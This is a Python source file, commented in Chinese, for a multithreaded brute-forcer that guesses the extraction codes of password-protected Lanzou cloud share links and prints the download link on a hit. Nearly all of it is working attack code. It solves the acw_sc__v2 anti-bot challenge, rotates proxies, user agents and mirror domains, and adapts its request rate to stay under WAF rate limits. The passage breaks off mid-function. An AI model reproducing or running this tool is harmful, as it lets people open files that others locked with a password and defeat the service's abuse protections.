#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
蓝奏云 (lanzou / lanzoui / lanzoux / lanzoup / lanzouw / lanrar ...) 分享链接提取码爆破器

覆盖两种分享页形态
------------------
A. 新版 (wwp.lanzoup.com 等, 接口在 apifile.woozooo.com)
   JS : $.ajax({ url:'https://apifile.woozooo.com/ajaxfile.php?file=<ID>',
                 data:{action:'downprocess', sign:isngis, kd:1, p:pwd} })
        var isngis='<base64 sign>';
   RSP: {"zt":1,"dom":"https://...","url":"<token>","inf":<文件名>}      <- 命中
        {"zt":0,"dom":"https://developer4.lanrar.com","url":0,"inf":"密码错误"}  <- 未命中

B. 老版 (ajaxm.php + <form>)
   RSP: {"zt":1,"dom":"...","url":"..."} / {"zt":0,...}

内置对抗能力
------------
* acw_sc__v2 阿里云盾挑战自动求解 (分享页/接口被盾时自动算 cookie 重放)
* 全局令牌桶限速 (--rps), 比 per-thread delay 更能压住 QPS
* 风控识别与指数退避: WAF 突发限流会返回 HTTP 200 + 正文 "403" 页面, 已专门识别;
  命中退避后全局暂停 30/60/120/240... 秒再续跑, 而不是把整轮当失败
* 多线程、代理池、断点续跑、逐候选日志

用法
----
  python lanzou_brute.py --url "https://wwp.lanzoup.com/iXXXXXXXX" --progressive --rps 2
  python lanzou_brute.py --url "https://wwp.lanzoup.com/iXXXXXXXX" --preset alnum --length 4 --threads 4 --rps 8
  python lanzou_brute.py --url "https://wwp.lanzoup.com/iXXXXXXXX" --wordlist pwd.txt
  python lanzou_brute.py --url "https://wwp.lanzoup.com/iXXXXXXXX" --proxy-file proxies.txt --rps 30 --log brute.log
"""

import argparse
import faulthandler
import itertools
import json
import random
import re
import sys
import threading
import time
import traceback
from queue import Queue, Empty
from urllib.parse import urljoin, urlparse

faulthandler.enable()          # 段错误/死锁时也把栈打出来

try:
    import requests
except ImportError:  # pragma: no cover
    sys.exit("缺少依赖: pip install requests")

for _s in (sys.stdout, sys.stderr):
    try:
        _s.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


# --------------------------------------------------------------------------- #
# 常量
# --------------------------------------------------------------------------- #
UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36 Edg/123.0.0.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:125.0) Gecko/20100101 Firefox/125.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
]

# 接口请求也只用桌面 UA, 避免拿到移动端返回格式
DESKTOP_POOL = [u for u in UA_POOL if any(k in u for k in ("Windows", "Macintosh", "Linux"))]

# 取分享页必须用桌面 UA: 服务端按 UA 分流, 手机 UA 会返回 m3.css 的
# 移动版页面 (不含密码表单/sign), 页面里只有 /tp/<id>?webtp=<token> 中转链接
DESKTOP_UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
              "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36")

# 分享页镜像域: 同一份分享在各镜像上通用, 取页端点各自独立限流,
# 某个域被限流就换下一个, 避免 sign 刷新把单一域打爆
MIRROR_HOSTS = ["wwp.lanzoup.com", "wwp.lanzouo.com", "wwp.lanzoui.com", "wwp.lanzouw.com",
                "wwp.lanzoux.com", "wwp.lanzoub.com", "wwp.lanzoue.com", "wwp.lanzouv.com"]

PRESETS = {    "digits": "0123456789",
    "lower": "abcdefghijklmnopqrstuvwxyz",
    "alnum": "abcdefghijklmnopqrstuvwxyz0123456789",
    "full": "abcdefghijklmnopqrstuvwxyz0123456789-_",
}

# --- acw_sc__v2 ---
PERM = [15, 35, 29, 24, 33, 16, 1, 38, 10, 9,
        19, 31, 40, 27, 22, 23, 25, 13, 6, 11,
        39, 18, 20, 8, 14, 21, 32, 26, 2, 30,
        7, 4, 17, 5, 3, 28, 34, 37, 12, 36]
ACW_KEY = "3000176000856006061501533003690027800375"
ARG1_RE = re.compile(r"var\s+arg1\s*=\s*'([0-9A-Fa-f]+)'")

# --- 分享页解析 ---
FORM_RE = re.compile(r"<form\b[^>]*>.*?</form>", re.S | re.I)
ACTION_RE = re.compile(r"\baction\s*=\s*[\"']?([^\"'\s>]+)", re.I)
INPUT_RE = re.compile(r"<input\b[^>]*>", re.I)
ATTR_RE = re.compile(r"([\w:-]+)\s*=\s*[\"']([^\"']*)[\"']")
NEW_AJAX_RE = re.compile(r"url\s*:\s*['\"]([^'\"]*ajaxfile\.php[^'\"]*)['\"]", re.I)
NEW_SIGN_VAR_RE = re.compile(r"var\s+([A-Za-z_$][\w$]*)\s*=\s*['\"]([A-Za-z0-9_\-+/=]{12,})['\"]", re.I)
NEW_SIGN_REF_RE = re.compile(r"['\"]?sign['\"]?\s*:\s*([A-Za-z_$][\w$]*)", re.I)
SIGN_PATTERNS = [
    re.compile(r"\bvar\s+sign\s*=\s*[\"']([^\"']+)[\"']", re.I),
    re.compile(r"[\"']sign[\"']\s*[:=]\s*[\"']([^\"']+)[\"']", re.I),
    re.compile(r"name\s*=\s*[\"']?sign[\"']?\s+value\s*=\s*[\"']([^\"']+)[\"']", re.I),
    re.compile(r"value\s*=\s*[\"']([^\"']+)[\"']\s+name\s*=\s*[\"']?sign[\"']?", re.I),
    re.compile(r"ajaxm\.php\?file=([\w]+)", re.I),
]
PWD_FIELD_NAMES = {"p", "pwd", "passwd", "password", "code", "pass"}

ERR_MARKERS = ("密码错误", "提取码错误", "密码不正确", "请输入密码", "密码不能为空", "密码格式")
LOCK_MARKERS = ("访问频繁", "请稍后再试", "过于频繁", "操作频繁", "被限制", "频繁", "验证",
                "too many", "blocked", "forbidden")


# --------------------------------------------------------------------------- #
# acw_sc__v2
# --------------------------------------------------------------------------- #
def unsbox(arg1: str) -> str:
    out = [""] * len(PERM)
    for x, ch in enumerate(arg1):
        for z, p in enumerate(PERM):
            if p == x + 1:
                out[z] = ch
    return "".join(out)


def calc_acw_sc_v2(arg1: str, key: str = ACW_KEY) -> str:
    u = unsbox(arg1)
    res = ""
    for i in range(0, min(len(u), len(key)), 2):
        v = int(u[i:i + 2], 16) ^ int(key[i:i + 2], 16)
        h = hex(v)[2:]
        res += ("0" + h) if len(h) == 1 else h
    return res


def is_challenge(html: str) -> bool:
    return bool(html) and "arg1" in html and ARG1_RE.search(html) is not None


def is_block_page(text: str) -> bool:
    """WAF 突发限流: HTTP 200 但正文是极简 403 页。"""
    if not text:
        return False
    t = text.strip()
    if len(t) > 400:
        return False
    return bool(re.search(r">\s*40[0-9]\s*<|^40[0-9]$", t))


def set_challenge_cookie(session, html, url):
    m = ARG1_RE.search(html or "")
    if not m:
        return False
    token = calc_acw_sc_v2(m.group(1))
    host = urlparse(url).hostname or ""
    doms = {host}
    if "." in host:
        doms.add("." + host.split(".", 1)[1])
    for d in doms:
        try:
            session.cookies.set("acw_sc__v2", token, domain=d, path="/")
        except Exception:
            pass
    return True


# --------------------------------------------------------------------------- #
# 分享页解析
# --------------------------------------------------------------------------- #
def origin_of(url: str) -> str:
    p = urlparse(url)
    return f"{p.scheme}://{p.netloc}"


def parse_share_page(html: str, base_url: str):
    """-> (ajax_url, base_fields, pwd_field, kind)"""
    m_url = NEW_AJAX_RE.search(html)
    if m_url:
        ajax_url = urljoin(base_url, m_url.group(1))
        sign = None
        ref = NEW_SIGN_REF_RE.search(html)
        if ref:
            mv = re.search(r"var\s+" + re.escape(ref.group(1)) + r"\s*=\s*['\"]([^'\"]+)['\"]", html)
            if mv:
                sign = mv.group(1)
        if not sign:
            cands = NEW_SIGN_VAR_RE.findall(html)
            if cands:
                sign = cands[-1][1]
        if sign:
            return ajax_url, {"action": "downprocess", "sign": sign, "kd": "1"}, "p", "A"

    for block in FORM_RE.findall(html):
        fields, pwd_field = {}, None
        for tag in INPUT_RE.findall(block):
            attrs = {k.lower(): v for k, v in ATTR_RE.findall(tag)}
            name = attrs.get("name")
            if not name:
                continue
            if (attrs.get("type") or "text").lower() == "password" or name.lower() in PWD_FIELD_NAMES:
                pwd_field = name
            fields[name] = attrs.get("value", "")
        if pwd_field or "sign" in fields:
            m = ACTION_RE.search(block)
            action = m.group(1) if m else "/ajaxm.php"
            fields.setdefault("action", "downprocess")
            fields.setdefault("kd", "1")
            return urljoin(base_url, action), fields, (pwd_field or "p"), "B"

    for pat in SIGN_PATTERNS:
        m = pat.search(html)
        if m:
            return (urljoin(base_url, "/ajaxm.php"),
                    {"action": "downprocess", "sign": m.group(1), "kd": "1"}, "p", "B")
    return None, None, None, None


def looks_mobile(html: str) -> bool:
    """移动版分享页特征: m3.css / <div class="mb">, 不含密码表单。"""
    return bool(html) and ("assets/share/m3.css" in html or 'class="mb"' in html)


def extract_meta(html: str):
    meta = {}
    m = re.search(r"ajaxfile\.php\?file=(\d+)", html, re.I)
    if m:
        meta["file_id"] = m.group(1)
    m = re.search(r"<title>([^<]*)</title>", html, re.I)
    if m:
        meta["title"] = m.group(1).strip()
    m = re.search(r"文件大小：([^\"<]+)", html)
    if m:
        meta["size"] = m.group(1).strip()
    m = re.search(r"class=\"n_file_infos\">([^<]+)<", html)
    if m:
        meta["date"] = m.group(1).strip()
    return meta


# --------------------------------------------------------------------------- #
# HTTP
# --------------------------------------------------------------------------- #
def base_headers(referer, ajax=False):
    h = {"User-Agent": random.choice(DESKTOP_POOL if ajax else UA_POOL),
         "Accept-Language": "zh-CN,zh;q=0.9,en;q=0.8",
         "Connection": "keep-alive"}
    if ajax:
        h.update({"Accept": "application/json, text/javascript, */*; q=0.01",
                  "X-Requested-With": "XMLHttpRequest",
                  "Origin": origin_of(referer),
                  "Referer": referer,
                  "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8"})
    else:
        h.update({"Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                  "Upgrade-Insecure-Requests": "1"})
    return h


def make_session(referer, proxy=None, cookie_header=None, cookies=None, ajax_headers=False, ua=None):
    s = requests.Session()
    s.headers.update(base_headers(referer, ajax_headers))
    if ua:
        s.headers["User-Agent"] = ua
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    if cookie_header:
        s.headers["Cookie"] = cookie_header
    elif cookies is not None:
        s.cookies.update(cookies)
    return s


def fetch_through_shield(session, url, timeout=25, rounds=5):
    r, n = None, 0
    for _ in range(rounds):
        r = session.get(url, timeout=timeout, allow_redirects=True)
        if not is_challenge(r.text):
            return r, n
        set_challenge_cookie(session, r.text, r.url)
        n += 1
    return r, n


def evaluate(resp):
    """-> ('hit'|'miss'|'lock'|'challenge'|'unknown', detail)"""
    txt = (resp.text or "").strip()
    if is_challenge(txt):
        return "challenge", txt
    if is_block_page(txt) or resp.status_code in (403, 409, 429, 503, 509):
        return "lock", f"HTTP {resp.status_code} {txt[:40]}"
    ctype = (resp.headers.get("Content-Type") or "").lower()
    if txt.startswith("{") or "json" in ctype:
        try:
            j = json.loads(txt)
        except Exception:
            j = None
        if isinstance(j, dict):
            inf = str(j.get("inf", ""))
            # sign 过期: zt 同样是 0, 必须与"密码错误"区分开, 否则整轮空转
            if "超时" in inf or "刷新" in inf:
                return "stale", j
            zt, uv = str(j.get("zt", "")), j.get("url")
            if zt == "1" and isinstance(uv, str) and uv:
                return "hit", j
            if zt in ("0", "2", "3"):
                return "miss", j
            if isinstance(uv, str) and uv and j.get("dom"):
                return "hit", j
            return "miss", j
    for k in LOCK_MARKERS:
        if k in txt:
            return "lock", txt[:200]
    for k in ERR_MARKERS:
        if k in txt:
            return "miss", txt[:200]
    return "unknown", txt[:200]


# --------------------------------------------------------------------------- #
# 全局限速 + 风控熔断
# --------------------------------------------------------------------------- #
class EndpointPool:
    """多镜像 /ajaxm.php 端点池。

    实测: 同一个 sign 在所有镜像域的 /ajaxm.php 上都有效, 而每个镜像域是
    独立的限流桶(单域可稳定跑 ~15 次/秒, apifile.woozooo.com 只有 2.5/秒)。
    所以把请求轮转到各镜像, 被掐的端点临时踢出, 吞吐可以翻 20 倍以上。
    """

    def __init__(self, urls, cooldown=90.0, per_ep_rps=8.0):
        self.urls = list(urls)
        self.cooldown = cooldown
        self.interval = (1.0 / per_ep_rps) if per_ep_rps and per_ep_rps > 0 else 0.0
        self._lk = threading.Lock()
        self._idx = 0
        self._cool = {u: 0.0 for u in self.urls}
        self._next = {u: 0.0 for u in self.urls}
        self.hits = {u: 0 for u in self.urls}
        self.blocks = {u: 0 for u in self.urls}

    def pick(self, stop):
        """挑一个既没冷却、又过了自身节流间隔的端点。全部忙则等待最短的那个。

        关键: 限流是"每端点"的, 所以节流也必须做在每端点粒度上。
        只做全局限速 + 轮转是不行的 —— 线程会挤在同一个域上把它打死。
        """
        while not stop.is_set():
            now = time.time()
            with self._lk:
                n = len(self.urls)
                for i in range(n):
                    u = self.urls[(self._idx + i) % n]
                    if self._cool[u] <= now and self._next[u] <= now:
                        if self.interval:
                            self._next[u] = now + self.interval
                        self._idx = (self._idx + i + 1) % n
                        return u
                wait = min(max(self._next[u], self._cool[u]) - now for u in self.urls)
            time.sleep(min(max(wait, 0.02), 0.5))
        return None

    def penalize(self, url):
        with self._lk:
            self.blocks[url] = self.blocks.get(url, 0) + 1
            self._cool[url] = max(self._cool.get(url, 0.0), time.time() + self.cooldown)

    def note_ok(self, url):
        with self._lk:
            self.hits[url] = self.hits.get(url, 0) + 1

    def alive(self):
        now = time.time()
        with self._lk:
            return sum(1 for u in self.urls if self._cool[u] <= now)

    def summary(self):
        with self._lk:
            return {u: (self.hits[u], self.blocks[u]) for u in self.urls}


class Gate:
    """令牌桶式全局 QPS 限制 + 风控熔断 + AIMD 自适应降速。

    固定速率硬扛会被 WAF 反复掐: 掐一次退避 30s, 恢复后还是原速率 -> 再掐。
    所以被掐时不仅退避, 还要把长期速率乘性下调(乘性减), 连续成功后加性小幅恢复,
    让速率自己收敛到当前 IP 的真实额度。
    """

    def __init__(self, rps, pause_base=30.0, reset_after=120.0,
                 adaptive=True, min_rps=0.4, start_factor=0.5):
        self.ceiling = (1.0 / rps) if rps and rps > 0 else 0.0   # 速率上限(最小间隔)
        self.floor = (1.0 / min_rps) if min_rps and min_rps > 0 else self.ceiling
        # 起手先跑上限的一半, 保守试探
        self.interval = self.ceiling / start_factor if self.ceiling > 0 else 0.0
        self.adaptive = adaptive
        self.pause_base = pause_base
        self.reset_after = reset_after
        self._lk = threading.Lock()
        self._next_at = 0.0
        self._paused_until = 0.0
        self.strikes = 0
        self._last_strike = 0.0
        self.penalties = 0
        self._ok_streak = 0

    def acquire(self, stop):
        while not stop.is_set():
            with self._lk:
                now = time.time()
                wait = max(self._next_at - now, self._paused_until - now)
                if wait <= 0:
                    self._next_at = now + self.interval
                    return True
            time.sleep(min(wait, 0.4))
        return False

    def penalize(self):
        with self._lk:
            now = time.time()
            if now - self._last_strike > self.reset_after:
                self.strikes = 0
            self.strikes += 1
            self._last_strike = now
            self.penalties += 1
            self._ok_streak = 0
            # 退避封顶到第 2 档, 主要靠降速而不是靠停
            p = self.pause_base * (2 ** min(self.strikes - 1, 1))
            self._paused_until = max(self._paused_until, now + p)
            if self.adaptive and self.interval > 0:
                self.interval = min(self.interval * 1.25, self.floor)
            return p, self.strikes

    def reward(self):
        """一次成功(非风控)的请求。攒够一批就小幅提速, 恢复到上限为止。"""
        if not self.adaptive or self.interval <= 0:
            return
        with self._lk:
            self._ok_streak += 1
            if self._ok_streak >= 40:
                self._ok_streak = 0
                self.interval = max(self.interval * 0.97, self.ceiling)

    def cur_rps(self):
        with self._lk:
            return (1.0 / self.interval) if self.interval > 0 else float("inf")

    def pause_left(self):
        with self._lk:
            return max(0.0, self._paused_until - time.time())


# --------------------------------------------------------------------------- #
# 候选生成
# --------------------------------------------------------------------------- #
def candidate_iter(args):
    if args.wordlist:
        with open(args.wordlist, "r", encoding="utf-8", errors="ignore") as f:
            words = [w.strip() for w in f if w.strip() and not w.startswith("#")]
        return iter(words), len(words)

    charset = args.charset + (args.charset.upper() if args.upper else "")
    charset = "".join(dict.fromkeys(charset))

    if args.progressive:
        lo, hi = args.length_min, args.length

        def gen():
            for L in range(lo, hi + 1):
                for c in itertools.product(charset, repeat=L):
                    yield "".join(c)

        return gen(), sum(len(charset) ** L for L in range(lo, hi + 1))

    return ("".join(c) for c in itertools.product(charset, repeat=args.length)), len(charset) ** args.length


# --------------------------------------------------------------------------- #
# 主体
# --------------------------------------------------------------------------- #
class Runner:
    def __init__(self, args, ajax_url, base_fields, pwd_field, referer, cookies, proxies):
        self.args = args
        self.ajax_url = ajax_url
        self.base_fields = base_fields
        self.pwd_field = pwd_field
        self.referer = referer
        self.cookies = cookies
        self.proxies = proxies
        self.gate = Gate(args.rps, args.lock_sleep)
        # 多镜像 /ajaxm.php 端点池: sign 跨域通用, 每个域独立限流
        if args.multi_endpoint and args.url:
            u0 = urlparse(args.url)
            urls = [f"{u0.scheme}://{h}/ajaxm.php" for h in args.mirrors]
            self.pool = EndpointPool(urls, args.endpoint_cooldown, args.per_endpoint_rps)
        else:
            self.pool = None
        self.lock = threading.Lock()
        self.refresh_lock = threading.Lock()
        self.refreshes = 0
        self.sign_born = time.time()
        self._mirror_idx = 0
        self.page_url = args.url
        self.q = Queue()
        self.stop = threading.Event()
        self.hit = None
        self.tested = 0
        self.locked = 0
        self.unknown = 0
        self.t0 = time.time()
        self.last_print = 0.0
        self._threads = []
        self.logf = open(args.log, "a", encoding="utf-8") if args.log else None

    # -- 进度 -------------------------------------------------------------- #
    def bump(self):
        do_refresh = False
        with self.lock:
            self.tested += 1
            now = time.time()
            if now - self.last_print >= 1.0:
                self.last_print = now
                rate = self.tested / max(now - self.t0, 1e-6)
                pl = self.gate.pause_left()
                tail = f" 暂停 {pl:4.0f}s" if pl > 0 else ""
                sys.stdout.write(f"\r[*] 已测 {self.tested:<8} {rate:6.2f} req/s   "
                                 f"当前限速 {self.gate.cur_rps():4.2f}/s   "
                                 f"风控 {self.locked:<4} 异常 {self.unknown:<4} "
                                 f"熔断 {self.gate.penalties} 刷新 {self.refreshes}{tail}   ")
                sys.stdout.flush()
            rv = self.args.refresh_every
            if rv and rv > 0 and self.tested % rv == 0:
                do_refresh = True
        if do_refresh:
            self.ensure_sign_fresh()

    def _do_refresh(self):
        """取页换 sign; 调用方必须已持有 refresh_lock。
        分享页端点与接口端点是独立限流桶, 且镜像域之间也独立, 所以逐个镜像尝试。"""
        if not self.page_url:
            return False
        u = urlparse(self.page_url)
        hosts = [u.netloc] + [h for h in self.args.mirrors if h != u.netloc]
        n = len(hosts)
        for i in range(n):
            idx = (self._mirror_idx + i) % n
            url = f"{u.scheme}://{hosts[idx]}{u.path}"
            s = None
            try:
                s = make_session(url, random.choice(self.proxies) if self.proxies else None,
                                 self.args.cookie, None, ua=DESKTOP_UA)
                r, _ = fetch_through_shield(s, url, timeout=self.args.timeout)
                if is_block_page(r.text) or r.status_code in (400, 403, 429, 503):
                    sys.stdout.write(f"\n[!] 取页被限流 {hosts[idx]} (HTTP {r.status_code}), 换镜像\n")
                    continue
                ajax_url, fields, _pwd, _kind = parse_share_page(r.text, r.url)
                if ajax_url and fields.get("sign"):
                    self.base_fields, self.ajax_url = fields, ajax_url
                    if not self.args.cookie:
                        self.cookies = s.cookies.get_dict()
                    self.sign_born = time.time()
                    self._mirror_idx = idx
                    with self.lock:
                        self.refreshes += 1
                        cnt = self.refreshes
                    sys.stdout.write(f"\n[*] 已刷新 sign (第 {cnt} 次, 候选 {self.tested}, "
                                     f"镜像 {hosts[idx]})\n")
                    return True
                sys.stdout.write(f"\n[!] {hosts[idx]} 未解析到 sign (len={len(r.text)}, "
                                 f"mobile={looks_mobile(r.text)})\n")
            except Exception as exc:
                sys.stdout.write(f"\n[!] 取页异常 {hosts[idx]}: {type(exc).__name__}: {exc}\n")
            finally:
                if s is not None:
                    s.close()
        pause, _ = self.gate.penalize()
        sys.stdout.write(f"[!] {n} 个镜像取页全部失败, 全局暂停 {pause:.0f}s\n")
        return False

    def ensure_sign_fresh(self, force=False):
        """单飞去抖刷新: 并发线程里只有一个真去取页, 且两次刷新之间有最小间隔。"""
        if not self.page_url:
            return
        threshold = self.args.min_refresh_gap if force else self.args.sign_ttl
        if (time.time() - self.sign_born) < threshold:
            return
        with self.refresh_lock:
            threshold = self.args.min_refresh_gap if force else self.args.sign_ttl
            if (time.time() - self.sign_born) < threshold:
                return                              # 别人刚刷完
            self._do_refresh()

    def logline(self, code, verdict, detail):
        if not self.logf:
            return
        try:
            d = json.dumps(detail, ensure_ascii=False) if isinstance(detail, dict) else str(detail)
            self.logf.write(f"{time.time():.3f}\t{code}\t{verdict}\t{d[:200]}\n")
            self.logf.flush()          # 必须 flush: 否则崩溃时缓冲区里的结果全丢
        except Exception:
            pass

    def success(self, code, detail):
        with self.lock:
            if self.hit is None:
                self.hit = (code, detail)
                self.stop.set()

    # -- 单次请求 ---------------------------------------------------------- #
    def try_code(self, session, code, proxy):
        data = dict(self.base_fields)
        data[self.pwd_field] = code
        for attempt in range(6):
            if self.stop.is_set():
                return "unknown", "stopped"
            self.ensure_sign_fresh()            # TTL 120~180s, 到点先换新 sign
            target = self.ajax_url
            if self.pool:
                target = self.pool.pick(self.stop)
                if target is None:
                    return "unknown", "stopped"
            if not self.gate.acquire(self.stop):
                return "unknown", "stopped"
            try:
                resp = session.post(target, data=data, timeout=self.args.timeout,
                                    allow_redirects=False)
            except requests.RequestException as exc:
                if self.pool:
                    self.pool.penalize(target)
                if proxy and self.proxies:
                    np_ = random.choice(self.proxies)
                    session.proxies = {"http": np_, "https": np_}
                time.sleep(0.5 * (attempt + 1))
                continue

            verdict, detail = evaluate(resp)

            if verdict == "challenge":
                set_challenge_cookie(session, resp.text, resp.url)
                continue
            if verdict == "stale":              # sign 过期, 立刻换新并重测同一个码
                self.ensure_sign_fresh(force=True)
                if self.cookies:
                    session.cookies.update(self.cookies)
                continue
            if verdict == "lock":
                with self.lock:
                    self.locked += 1
                if self.pool:
                    # 端点池模式下只冷却出问题的那个域, 不做全局停摆
                    self.pool.penalize(target)
                else:
                    pause, strikes = self.gate.penalize()
                    if strikes <= 2:
                        sys.stdout.write(f"\n[!] 触发风控, 全局暂停 {pause:.0f}s 后继续 (第 {strikes} 次)\n")
                if self.proxies:
                    np_ = random.choice(self.proxies)
                    session.proxies = {"http": np_, "https": np_}
                session.headers["User-Agent"] = random.choice(DESKTOP_POOL)
                continue
            if verdict == "unknown" and attempt < 2:
                time.sleep(0.4 * (attempt + 1))
                continue
            if verdict == "miss":
                self.gate.reward()               # 成功一次, 攒批提速
                if self.pool:
                    self.pool.note_ok(target)
            return verdict, detail
        return "unknown", "重试耗尽"

    # -- 线程 -------------------------------------------------------------- #
    def worker(self, wid):
        session = make_session(self.referer, None, self.args.cookie, self.cookies, ajax_headers=True)
        # 错峰启动: 否则重启瞬间 N 个线程同时开火, 必吃一发风控
        if self.args.stagger > 0:
            time.sleep(random.uniform(0, self.args.stagger))
        try:
            while not self.stop.is_set():
                try:
                    code = self.q.get_nowait()
                except Empty:
                    return
                proxy = None
                if self.proxies:
                    proxy = random.choice(self.proxies)
                    session.proxies = {"http": proxy, "https": proxy}
                if self.cookies:
                    session.cookies.update(self.cookies)   # 跟上刷新后的 cookie/sign 组合

                verdict, detail = self.try_code(session, code, proxy)
                self.logline(code, verdict, detail)
                if verdict == "hit":
                    self.success(code, detail)
                    return
                if verdict == "stale":          # 没测成, 放回队列, 不计入已测
                    self.q.put(code)
                    time.sleep(0.5)
                    continue
                if verdict == "unknown":
                    with self.lock:
                        self.unknown += 1
                    if self.args.verbose:
                        sys.stdout.write(f"\n[?] {code} -> {str(detail)[:160]}\n")
                self.bump()
                if self.args.delay:
                    time.sleep(self.args.delay * random.random())
        finally:
            session.close()

    # -- 主循环 ------------------------------------------------------------ #
    def run(self, gen, total):
        CHUNK = 5000
        idx, exhausted = 0, False
        while not exhausted and not self.stop.is_set():
            filled = 0
            for code in gen:
                idx += 1
                if idx <= self.args.start:
                    continue
                if self.stop.is_set():
                    break
                self.q.put(code)
                filled += 1
                if filled >= CHUNK:
                    break
            else:
                exhausted = True
            if filled == 0:
                break
            self.spawn()

        for t in self._threads:
            t.join()

        sys.stdout.write("\n")
        elapsed = time.time() - self.t0
        if self.hit:
            code, detail = self.hit
            print(f"[+] 命中! 提取码 = {code}")
            if isinstance(detail, dict):
                dom, u = detail.get("dom") or "", detail.get("url") or ""
                link = u if str(u).startswith("http") else (f"{dom}/file/{u}" if dom and u else "")
                if link:
                    print(f"[+] 下载直链: {link}")
                if detail.get("inf"):
                    print(f"[+] 文件名  : {detail['inf']}")
                print(f"[+] 原始返回: {json.dumps(detail, ensure_ascii=False)[:400]}")
            else:
                print(f"[+] 原始返回: {str(detail)[:400]}")
            if self.args.checkpoint:
                _write_json(self.args.checkpoint, {"hit": code, "detail": detail,
                                                   "url": self.referer, "tested": self.tested})
            return 0
        print(f"[-] 未命中。共测 {self.tested} 个, 耗时 {elapsed:.1f}s, "
              f"风控 {self.locked} 次 / 熔断 {self.gate.penalties} 次, 异常 {self.unknown}")
        return 1

    def spawn(self):
        for i in range(self.args.threads):
            if self.q.empty():
                break
            t = threading.Thread(target=self.worker, args=(i,), daemon=True)
            t.start()
            self._threads.append(t)
        while any(t.is_alive() for t in self._threads) and not self.stop.is_set():
            time.sleep(0.15)
        self._threads = [t for t in self._threads if t.is_alive()]


def _write_json(path, obj):
    try:
        with open(path, "w", encoding="utf-8") as f:
            json.dump(obj, f, ensure_ascii=False, indent=2)
    except OSError as exc:
        print(f"[!] 写文件失败: {exc}")


# --------------------------------------------------------------------------- #
# CLI
# --------------------------------------------------------------------------- #
def build_parser():
    p = argparse.ArgumentParser(description="蓝奏云分享链接提取码爆破",
                                formatter_class=argparse.ArgumentDefaultsHelpFormatter)
    src = p.add_argument_group("目标")
    src.add_argument("--url", help="分享页 URL")
    src.add_argument("--ajax", help="直接指定 ajax 接口 (配合 --sign)")
    src.add_argument("--sign", help="已知 sign")
    src.add_argument("--referer", help="Referer (默认取 --url)")
    src.add_argument("--cookie", help="手工 Cookie 串 (需含 acw_sc__v2)")
    src.add_argument("--mirrors", default=",".join(MIRROR_HOSTS),
                     help="取页镜像域候选列表, 逗号分隔; 被限流会自动轮转")

    g = p.add_argument_group("候选空间")
    g.add_argument("--preset", choices=sorted(PRESETS), help="字符集预设, 覆盖 --charset")
    g.add_argument("--charset", default=PRESETS["alnum"])
    g.add_argument("--length", type=int, default=4, help="最大长度")
    g.add_argument("--length-min", type=int, default=1, help="--progressive 起始长度")
    g.add_argument("--progressive", action="store_true", help="从 length-min 递增到 length")
    g.add_argument("--upper", action="store_true", help="追加 A-Z")
    g.add_argument("--wordlist", help="字典文件")

    a = p.add_argument_group("性能与对抗")
    a.add_argument("--threads", type=int, default=4)
    a.add_argument("--rps", type=float, default=2.0, help="全局每秒请求上限 (0=不限, 慎用)")
    a.add_argument("--delay", type=float, default=0.0, help="线程内每请求额外随机抖动上限(秒)")
    a.add_argument("--timeout", type=float, default=10.0)
    a.add_argument("--proxy-file", help="代理池文件")
    a.add_argument("--lock-sleep", type=float, default=30.0, help="风控退避基数(秒), 逐次翻倍")
    a.add_argument("--start", type=int, default=0, help="跳过前 N 个候选")
    a.add_argument("--refresh-every", type=int, default=0,
                   help="每 N 个候选额外刷新一次 sign (0=不按数量触发)")
    a.add_argument("--sign-ttl", type=float, default=110.0,
                   help="sign 保鲜阈值(秒): 超过就重新取页换 sign; 实测 TTL 120~180s")
    a.add_argument("--min-refresh-gap", type=float, default=40.0,
                   help="两次取页刷新之间的最小间隔(秒), 防并发暴刷把分享页端点打限流")
    a.add_argument("--multi-endpoint", action="store_true",
                   help="走多镜像 /ajaxm.php 端点池 (sign 跨域通用, 每个域独立限流, 实测提速 20x+)")
    a.add_argument("--endpoint-cooldown", type=float, default=90.0,
                   help="某个镜像端点被限流后的冷却时间(秒)")
    a.add_argument("--per-endpoint-rps", type=float, default=8.0,
                   help="单个镜像端点的独立速率上限(实测单域可稳跑约 15/s, 8/s 留余量)")
    a.add_argument("--checkpoint", help="命中后写结果 JSON")
    a.add_argument("--log", help="逐候选结果追加写日志")
    a.add_argument("--verbose", action="store_true")
    a.add_argument("--stagger", type=float, default=2.0,
                   help="线程启动错峰上限(秒), 防止重启瞬间并发开火触发风控")
    return p


def main():
    args = build_parser().parse_args()
    if args.preset:
        args.charset = PRESETS[args.preset]
    args.mirrors = [h.strip() for h in args.mirrors.split(",") if h.strip()]

    proxies = []
    if args.proxy_file:
        with open(args.proxy_file, "r", encoding="utf-8", errors="ignore") as f:
            proxies = [ln.strip() for ln in f if ln.strip() and not ln.startswith("#")]
        print(f"[*] 载入代理 {len(proxies)} 个")

    cookies, referer = None, args.referer or args.url

    if args.url:
        ajax_url = fields = pwd_field = kind = None
        desktop_uas = [DESKTOP_UA] + [u for u in UA_POOL
                                      if any(k in u for k in ("Windows", "Macintosh", "Linux"))]
        seed, r, rounds = None, None, 0
        for attempt, ua in enumerate(desktop_uas):
            seed = make_session(args.url, random.choice(proxies) if proxies else None,
                                args.cookie, ua=ua)
            try:
                r, rounds = fetch_through_shield(seed, args.url, timeout=args.timeout)
            except requests.RequestException as exc:
